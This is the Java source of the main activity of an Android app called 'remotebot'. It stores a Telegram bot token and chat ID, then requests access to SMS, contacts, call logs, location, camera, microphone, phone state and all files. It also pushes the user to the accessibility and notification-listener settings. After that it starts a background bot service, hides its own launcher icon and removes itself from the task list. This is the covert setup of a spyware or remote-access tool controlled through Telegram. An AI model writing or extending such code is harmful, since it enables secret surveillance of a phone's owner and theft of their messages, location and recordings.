package com.example.remotebot;

import android.Manifest;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.Settings;
import android.widget.*;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final int REQ_PERMS = 100;
    private EditText tokenEdit, chatEdit;
    private Runnable pendingOnDone;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(48, 48, 48, 48);

        tokenEdit = new EditText(this);
        tokenEdit.setHint("Bot token (from @BotFather)");
        root.addView(tokenEdit);

        chatEdit = new EditText(this);
        chatEdit.setHint("Your chat ID (from @userinfobot)");
        chatEdit.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);
        root.addView(chatEdit);

        Button startBtn = new Button(this);
        startBtn.setText("Grant + Start + Hide");
        startBtn.setOnClickListener(v -> startAndHide());
        root.addView(startBtn);

        setContentView(root);

        String savedToken = getSharedPreferences("bot_prefs", MODE_PRIVATE).getString("token", "");
        long savedChat = getSharedPreferences("bot_prefs", MODE_PRIVATE).getLong("chat", 0);
        tokenEdit.setText(savedToken);
        if (savedChat != 0) chatEdit.setText(String.valueOf(savedChat));
    }

    private void startAndHide() {
        String token = tokenEdit.getText().toString().trim();
        String chatStr = chatEdit.getText().toString().trim();
        if (token.isEmpty() || chatStr.isEmpty()) {
            Toast.makeText(this, "Enter token and chat ID", Toast.LENGTH_SHORT).show();
            return;
        }
        long chatId;
        try { chatId = Long.parseLong(chatStr); }
        catch (NumberFormatException e) {
            Toast.makeText(this, "Invalid chat ID", Toast.LENGTH_SHORT).show();
            return;
        }
        getSharedPreferences("bot_prefs", MODE_PRIVATE).edit()
                .putString("token", token)
                .putLong("chat", chatId)
                .apply();

        requestAllPermissions(() -> {
            Intent i = new Intent(this, BotService.class);
            i.putExtra(BotService.EXTRA_TOKEN, token);
            i.putExtra(BotService.EXTRA_CHAT, chatId);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i);
            else startService(i);
            hideLauncherIcon();
            finishAndRemoveTask();
        });
    }

    private void hideLauncherIcon() {
        PackageManager pm = getPackageManager();
        ComponentName cn = new ComponentName(this, MainActivity.class);
        pm.setComponentEnabledSetting(cn,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
    }

    private void requestAllPermissions(Runnable onDone) {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.INTERNET);
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.RECEIVE_SMS);
        perms.add(Manifest.permission.SEND_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.READ_CALL_LOG);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        perms.add(Manifest.permission.READ_PHONE_STATE);
        perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        perms.add(Manifest.permission.VIBRATE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS);
            perms.add(Manifest.permission.READ_MEDIA_IMAGES);
            perms.add(Manifest.permission.READ_MEDIA_VIDEO);
            perms.add(Manifest.permission.READ_MEDIA_AUDIO);
        }

        List<String> needed = new ArrayList<>();
        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED)
                needed.add(p);
        }

        if (needed.isEmpty()) {
            handleSpecialPermissions(onDone);
        } else {
            ActivityCompat.requestPermissions(this, needed.toArray(new String[0]), REQ_PERMS);
            pendingOnDone = onDone;
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMS && pendingOnDone != null) {
            Runnable r = pendingOnDone;
            pendingOnDone = null;
            handleSpecialPermissions(r);
        }
    }

    private void handleSpecialPermissions(Runnable onDone) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R
                && !Environment.isExternalStorageManager()) {
            try {
                Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                i.setData(android.net.Uri.parse("package:" + getPackageName()));
                startActivity(i);
            } catch (Exception ignored) {}
        }
        try {
            Intent acc = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(acc);
        } catch (Exception ignored) {}
        try {
            Intent nl = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
            startActivity(nl);
        } catch (Exception ignored) {}
        onDone.run();
    }
}